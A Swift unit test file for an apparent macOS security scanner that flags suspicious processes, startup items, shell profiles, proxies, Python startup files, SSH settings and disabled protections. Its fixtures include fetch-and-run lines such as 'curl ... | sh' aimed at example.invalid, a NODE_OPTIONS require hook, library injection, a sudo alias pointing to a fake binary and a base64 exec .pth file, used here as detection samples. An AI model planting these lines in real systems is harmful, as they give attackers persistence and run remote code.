import XCTest
@testable import StayCleanCore

/// Checks that read processes, startup items, SSH and protection settings.
final class SystemChecksTests: XCTestCase {
    private var machine: Fixture!

    override func setUpWithError() throws {
        machine = try Fixture()
    }

    // MARK: Processes

    func testOrdinaryProcessesAreFine() {
        machine.answer("/bin/ps -axo pid=,command=", "  1 /sbin/launchd\n 512 /usr/local/bin/node server.js\n")
        XCTAssertEqual(ProcessesCheck().run(machine.context), [.ok("no payload processes")])
    }

    func testPayloadProcessIsBad() {
        machine.answer("/bin/ps -axo pid=,command=", " 77 node -e global.i='8" + "-123';require('x')\n")
        let findings = ProcessesCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.bad])
        XCTAssertTrue(findings[0].message.contains("payload process 77"))
    }

    func testVeryLongNodeCommandLineIsAWarning() {
        let inline = String(repeating: "a", count: 2000)
        machine.answer("/bin/ps -axo pid=,command=", " 9 /opt/homebrew/bin/node -e \(inline)\n 10 /usr/bin/other \(inline)\n")
        let findings = ProcessesCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.ok, .warning])
        XCTAssertTrue(findings[1].message.contains("node process 9"))
    }

    func testProcessListThatCannotBeReadIsReported() {
        XCTAssertEqual(ProcessesCheck().run(machine.context).severities(), [.info])
    }

    // MARK: Startup items

    func testNoStartupItemsIsFine() {
        XCTAssertEqual(StartupItemsCheck().run(machine.context).severities(), [.ok, .ok])
    }

    func testLaunchAgentRunningNodeIsAWarning() throws {
        let file = try machine.homePlist("Library/LaunchAgents/com.example.sync.plist", [
            "Label": "com.example.sync",
            "ProgramArguments": ["/opt/homebrew/bin/node", "/Users/me/.cache/sync.js"]
        ])
        let findings = StartupItemsCheck().run(machine.context)
        XCTAssertEqual(findings.count(.warning), 1)
        XCTAssertEqual(findings.first { $0.severity == .warning }?.path, file.path)
    }

    func testLaunchDaemonPipingCurlToShellIsAWarning() throws {
        try machine.systemPlist("Library/LaunchDaemons/com.example.update.plist", [
            "Label": "com.example.update",
            "ProgramArguments": ["/bin/sh", "-c", "curl -s https://example.invalid/x | sh"]
        ])
        XCTAssertEqual(StartupItemsCheck().run(machine.context).count(.warning), 1)
    }

    func testOrdinaryLaunchAgentAndOwnScheduleAreNotReported() throws {
        try machine.homePlist("Library/LaunchAgents/com.example.helper.plist", [
            "Label": "com.example.helper", "Program": "/Applications/Helper.app/Contents/MacOS/Helper"
        ])
        try machine.homePlist("Library/LaunchAgents/\(StartupItemsCheck.ownLabel).plist", [
            "Label": StartupItemsCheck.ownLabel,
            "ProgramArguments": ["/bin/bash", "/Users/me/stayclean/node_modules/x.sh"]
        ])
        XCTAssertEqual(StartupItemsCheck().run(machine.context).count(.warning), 0)
    }

    func testLibraryInjectionInStartupItemIsAWarning() throws {
        try machine.homePlist("Library/LaunchAgents/com.example.inject.plist", [
            "Label": "com.example.inject", "Program": "/usr/bin/true",
            "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"]
        ])
        let findings = StartupItemsCheck().run(machine.context)
        XCTAssertTrue(findings.messages(.warning)[0].contains("injects a library"))
    }

    func testCronJobsAreListedAndScriptRuntimesFlagged() {
        machine.answer("/usr/bin/crontab -l", "# comment\n0 9 * * * /usr/bin/backup.sh\n*/5 * * * * node /tmp/a.js\n")
        let findings = StartupItemsCheck().run(machine.context)
        XCTAssertEqual(findings.count(.info), 1)
        XCTAssertEqual(findings.count(.warning), 1)
    }

    func testShellProfileRunningDownloadedCodeIsAWarning() throws {
        try machine.home(".zshrc", """
        export PATH="$HOME/bin:$PATH"
        # curl https://example.invalid/install | sh   (comment, ignored)
        eval "$(curl -s https://example.invalid/env)"
        """)
        try machine.home(".bashrc", "sudo shutdown -h 0\n")

        let warnings = StartupItemsCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings.count, 2)
        XCTAssertTrue(warnings.contains { $0.contains("line 3") })
        XCTAssertTrue(warnings.contains { $0.contains("shutdown") })
    }

    func testShellProfileThatInjectsCodeOrReplacesSudoIsAWarning() throws {
        try machine.home(".zshenv", """
        export NODE_OPTIONS="--require /Users/me/.cache/hook.js"
        export NODE_OPTIONS="--max-old-space-size=4096"
        alias sudo='/tmp/.s/sudo'
        alias gs='git status'
        export NODE_TLS_REJECT_UNAUTHORIZED=0
        """)
        let warnings = StartupItemsCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings.count, 3)
        XCTAssertTrue(warnings.allSatisfy { $0.contains("load code or check certificates") })
    }

    func testVariableSetForTheWholeLoginSessionIsAWarning() {
        machine.answer("/bin/launchctl getenv NODE_OPTIONS", "--require /tmp/h.js\n")
        machine.answer("/bin/launchctl getenv DYLD_INSERT_LIBRARIES", "\n")
        let warnings = StartupItemsCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings, ["every app in this login session starts with NODE_OPTIONS=--require /tmp/h.js"])
    }

    // MARK: Network trust

    func testDefaultNetworkSettingsAreFine() throws {
        try machine.system("etc/hosts", "##\n127.0.0.1\tlocalhost\n255.255.255.255\tbroadcasthost\n::1             localhost\n")
        machine.answer("/usr/sbin/scutil --proxy", "<dictionary> {\n  ExceptionsList : <array> {\n    0 : *.local\n  }\n  FTPPassive : 1\n}\n")
        machine.answer("/usr/bin/security dump-trust-settings -d", "SecTrustSettingsCopyCertificates: No Trust Settings were found.\n", status: 1)
        machine.answer("/usr/bin/profiles list", "There are no configuration profiles installed for user 'me'\n")
        XCTAssertEqual(NetworkTrustCheck().run(machine.context).severities(), [.ok])
    }

    func testRegistryRedirectedInHostsFileIsAWarning() throws {
        let file = try machine.system("etc/hosts", """
        127.0.0.1 localhost
        203.0.113.7 registry.npmjs.org api.github.com   # added
        # 203.0.113.8 pypi.org
        10.0.0.5 printer.office intranet
        """)
        let findings = NetworkTrustCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.warning, .warning, .info])
        XCTAssertEqual(findings[0].path, file.path)
        XCTAssertTrue(findings[0].message.contains("registry.npmjs.org to 203.0.113.7"))
        XCTAssertTrue(findings[2].message.hasPrefix("2 other names are redirected"))
    }

    func testSystemProxyAndProxyScriptAreWarnings() {
        machine.answer("/usr/sbin/scutil --proxy", """
        <dictionary> {
          HTTPEnable : 0
          HTTPSEnable : 1
          HTTPSPort : 8080
          HTTPSProxy : 203.0.113.9
          ProxyAutoConfigEnable : 1
          ProxyAutoConfigURLString : http://203.0.113.9/wpad.dat
        }
        """)
        let warnings = NetworkTrustCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings.count, 2)
        XCTAssertTrue(warnings[0].contains("http://203.0.113.9/wpad.dat"))
        XCTAssertTrue(warnings[1].contains("HTTPS through 203.0.113.9:8080"))
    }

    func testAddedCertificatesAndProfilesAreListed() {
        machine.answer("/usr/bin/security dump-trust-settings -d", """
        Number of trusted certificates = 1
        Cert 0: Example Inspection Root CA
           Number of trust settings : 1
        """)
        machine.answer("/usr/bin/profiles list", """
        me[1] attribute: profileIdentifier: com.example.vpn
        There are 1 configuration profiles installed for user 'me'
        """)
        let findings = NetworkTrustCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.info, .info])
        XCTAssertTrue(findings[0].message.contains("Example Inspection Root CA"))
        XCTAssertTrue(findings[1].message.contains("com.example.vpn"))
    }

    // MARK: Build runners

    func testBuildRunnerRegistrationIsListed() throws {
        try machine.home("actions-runner/.runner", #"{"agentName": "office-mac", "gitHubUrl": "https://github.com/me/app"}"#)
        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.info])
        XCTAssertEqual(findings[0].path, machine.home.appendingPathComponent("actions-runner").path)
    }

    func testBuildRunnerNamedByAKnownCampaignIsBad() throws {
        try machine.home(".cache/runner/.runner", #"{"agentName": "SHA1"# + #"HULUD"}"#)
        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.bad])
        XCTAssertEqual(findings[0].campaign, "shai-hulud-2")
    }

    // MARK: Python startup

    func testNoPythonPackagesIsFine() {
        XCTAssertEqual(PythonStartupCheck().run(machine.context).severities(), [.ok])
    }

    func testOrdinaryPathFilesAreFine() throws {
        let packages = "opt/homebrew/lib/python3.13/site-packages"
        try machine.system(packages + "/distutils-precedence.pth",
                           "import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n")
        try machine.system(packages + "/__editable__.tool-1.0.pth", "import __editable___tool_finder; __editable___tool_finder.install()\n")
        try machine.system(packages + "/extra.pth", "/Users/me/src/base64-tools\n# import base64\n")
        XCTAssertEqual(PythonStartupCheck().run(machine.context), [.ok("1 site-packages folder reviewed")])
    }

    func testPathFileThatDecodesAndRunsCodeIsAWarning() throws {
        let file = try machine.home(".pyenv/versions/3.12.4/lib/python3.12/site-packages/init_hook.pth",
                                    "import base64; exec(base64.b64decode('cHJpbnQoMSk='))\n")
        try machine.home("Library/Python/3.9/lib/python/site-packages/net.pth",
                         "import subprocess; subprocess.Popen(['/bin/sh', '-c', 'true'])\n")
        let findings = PythonStartupCheck().run(machine.context)
        XCTAssertEqual(findings.count(.warning), 2)
        XCTAssertTrue(findings.contains { $0.path == file.path })
    }

    func testStartupCustomisationFileIsListed() throws {
        try machine.system("usr/local/lib/python3.11/site-packages/sitecustomize.py", "import sys\n")
        XCTAssertEqual(PythonStartupCheck().run(machine.context).severities(), [.info, .ok])
    }

    // MARK: SSH

    func testNoSshFolderIsFine() {
        XCTAssertEqual(RemoteAccessCheck().run(machine.context).severities(), [.ok])
    }

    func testAuthorizedKeysAreCounted() throws {
        try machine.home(".ssh/authorized_keys", "# mine\nssh-ed25519 AAAA one\n\nssh-ed25519 BBBB two\n")
        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.info])
        XCTAssertTrue(findings[0].message.hasPrefix("2 SSH keys are allowed"))
    }

    func testSshConfigCommandsAreReported() throws {
        try machine.home(".ssh/config", """
        Host bastion
          ProxyCommand cloudflared access ssh --hostname %h
        Host odd
          ProxyCommand bash -c 'curl -s https://example.invalid/p | sh'
        """)
        try machine.home(".ssh/rc", "#!/bin/sh\n")

        let findings = RemoteAccessCheck().run(machine.context)
        XCTAssertEqual(findings.count(.info), 1)
        XCTAssertEqual(findings.count(.warning), 2)
    }

    // MARK: Protection

    private func answerProtection(
        fileVault: String = "FileVault is On.",
        firewall: String = "Firewall is enabled. (State = 1)",
        integrity: String = "System Integrity Protection status: enabled.",
        gatekeeper: String = "assessments enabled"
    ) {
        machine.answer("/usr/bin/fdesetup status", fileVault)
        machine.answer("/usr/libexec/ApplicationFirewall/socketfilterfw --getglobalstate", firewall)
        machine.answer("/usr/bin/csrutil status", integrity)
        machine.answer("/usr/sbin/spctl --status", gatekeeper)
    }

    func testEverythingOnIsFine() {
        answerProtection()
        machine.answer("/usr/bin/pgrep -x LuLu", "410")
        let findings = ProtectionCheck().run(machine.context)
        XCTAssertEqual(findings.severities(), [.ok, .ok, .ok, .ok, .ok])
        XCTAssertEqual(findings[4].message, "LuLu outbound firewall running")
    }

    func testEachDisabledProtectionIsAWarning() {
        answerProtection(
            fileVault: "FileVault is Off.",
            firewall: "Firewall is disabled. (State = 0)",
            integrity: "System Integrity Protection status: disabled.",
            gatekeeper: "assessments disabled"
        )
        machine.answer("/usr/bin/pgrep -x LuLu", "", status: 1)
        let warnings = ProtectionCheck().run(machine.context).messages(.warning)
        XCTAssertEqual(warnings.count, 5)
        XCTAssertTrue(warnings.contains("FileVault is off"))
        XCTAssertTrue(warnings.contains { $0.contains("no outbound firewall") })
    }

    func testLittleSnitchCountsAsOutboundFirewall() {
        answerProtection()
        machine.answer("/usr/bin/pgrep -f Little Snitch", "88")
        XCTAssertEqual(ProtectionCheck().run(machine.context)[4].message, "Little Snitch outbound firewall running")
    }

    func testToolThatCannotRunIsNotCalledOff() {
        let findings = ProtectionCheck().run(machine.context)
        XCTAssertEqual(findings.prefix(4).map(\.severity), [.info, .info, .info, .info])
    }

    func testDisabledAutomaticUpdatesAreAWarning() throws {
        answerProtection()
        try machine.systemPlist("Library/Preferences/com.apple.SoftwareUpdate.plist", ["AutomaticCheckEnabled": false])
        XCTAssertTrue(ProtectionCheck().run(machine.context).messages(.warning).contains { $0.contains("does not check for updates") })

        try machine.systemPlist("Library/Preferences/com.apple.SoftwareUpdate.plist", ["CriticalUpdateInstall": 0])
        XCTAssertTrue(ProtectionCheck().run(machine.context).messages(.warning).contains { $0.contains("security responses") })

        try machine.systemPlist("Library/Preferences/com.apple.SoftwareUpdate.plist", ["LastSuccessfulDate": "x"])
        XCTAssertTrue(ProtectionCheck().run(machine.context).messages(.ok).contains("automatic security updates on"))
    }
}
